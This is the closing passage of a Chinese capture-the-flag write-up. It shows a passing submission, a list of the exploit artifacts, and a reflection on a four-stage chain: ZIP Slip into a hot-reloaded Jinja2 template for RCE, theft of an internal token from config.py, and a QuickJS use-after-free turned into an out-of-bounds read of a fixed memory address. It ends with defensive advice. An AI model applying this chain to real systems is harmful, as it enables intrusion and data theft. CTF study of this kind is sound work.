platform submit -> {"is_pass":true,"score":779.92,"is_duplicate":false}
```

复现产物（通用命名）：

| Filename | 用途 |
|---|---|
| `get_edgerunner.py` | 包握手、分块下载、AES-GCM 解密 |
| `edgerunner_pkg/edgerunner.bin` | 解密还原出的节点 QuickJS 二进制 |
| `flagcrypto.py` | Flag 预加载密文解密器（含 `--self-test` / `--info`） |
| `exploit_final.js` | 最终远程利用 JS |
| `leak_remote1.bin` | 从 `0x758880` 读出的 64 字节 |

---

## Reflection

EdgeRunner 的核心不是 `image-resizer`，也不是控制台里的普通函数部署功能，而是一条分为四层的链：

1. **Web 层**：部署接口 ZIP Slip 写入 Jinja2 404 模板，拿到 `www-data` RCE；
2. **平台层**：从 `config.py` 拿到内部执行 token，通过 AES-GCM 包协议解密 `edgerunner` 运行时；
3. **线索层**：`/tmp/update.log` 揭示 “Patched” 只是 UI，真正节点运行的是被 pin 回滚的 `quickjs-2026-06-04`，存在 CVE-2026-41337；
4. **PWN 层**：被定制的 `Uint8Array` 在固定长度 ArrayBuffer detach 后保留 stale `ptr` 与 `count=1`，且 `typed_array_is_oob` 对 detached 状态的判断被绕过；利用 64 字节小对象分配器将 1 字节 UAF 升级为 255 字节 OOB，再篡改相邻 `JSArrayBuffer` 的 `data` 指针指向固定 BSS `0x758880`，从而读出预加载的 flag 密文；最后用从二进制常量还原的自定义 CBC 密码解密得到 flag。

关键经验与踩坑：

1. **先排除烟雾弹**：`image-resizer` 的版本差异、releases 页面和 dashboard 上的 `Patched` 都是干扰项；真正可用入口是部署接口的文件写入，真正补丁/回滚线索在 `/tmp/update.log`。
2. **模板热加载是低成本 RCE 放大器**：`TEMPLATES_AUTO_RELOAD=True` 与 404 错误页动态渲染让一个任意文件写立刻升级为 SSTI RCE；ZIP Slip 返回的 `files` 数组也直接暴露了穿越路径。
3. **加密包协议必须按源码细节实现**：`edgerunner` 使用 `INTERNAL_API_TOKEN`（不是公共包的 `PUBLIC_PACKAGE_SECRET`）作为 HKDF ikm，salt 是 128-bit `package_nonce`，chunk 需要同时带 12 字节 nonce 与 AAD，HMAC proof 要覆盖 challenge nonce；27 块全部解密后校验 SHA-256 才能确认还原正确。
4. **先逆向 preload 再打漏洞**：二进制在降权前完成 flag 读取和自定义 CBC 加密，并擦除了栈上的明文与轮密钥；只有理解了 BSS 固定布局 `0x758880 + 0x758888` 和轮密钥可从 `.rodata` 重建，才知道任意读只需读 64 字节。
5. **两个定制分支缺一不可**：`js_array_buffer_update_typed_arrays` 保留 `ptr` 并设置 `count=1`，`typed_array_is_oob` 在 detached 时只检查 `count == 0 || ptr == NULL`，两者组合才让悬空 view 继续通过边界检查。
6. **分配器大小类决定利用形态**：`ArrayBuffer(56)` 的 backing store 和 `JSArrayBuffer` 结构体都落在 64 字节类，`ArrayBuffer(64)` 的 backing store 落在 72 字节类；利用中通过扫描 `64/128/192` 偏移提升稳定性，并记得在创建 `leak` 后恢复 `rw.data` 避免退出时 free 非法地址。
7. **限流与共享实例下要保持克制**：高速探测会触发指数退避 429；`X-Forwarded-For` 伪造无效；利用链只需要少量高价值请求，模板覆盖和 RCE 在共享环境里也可能被其他选手的测试影响，需要按返回内容判断当前状态。

防御侧建议：部署解压应使用 `realpath`/`commonpath` 或逐条校验 ZIP entry，禁止绝对路径与 `..`；模板目录不应与上传解压目录共享可写权限；内部 token 不应与 Web 层明文配置同权限暴露；对预加载敏感数据的运行时，应启用 PIE/ASLR 并避免把敏感密文和可重建的密钥材料放在固定地址；QuickJS 等解释器应锁定经过校验的补丁版本，并防止本地陈旧索引将版本回滚。
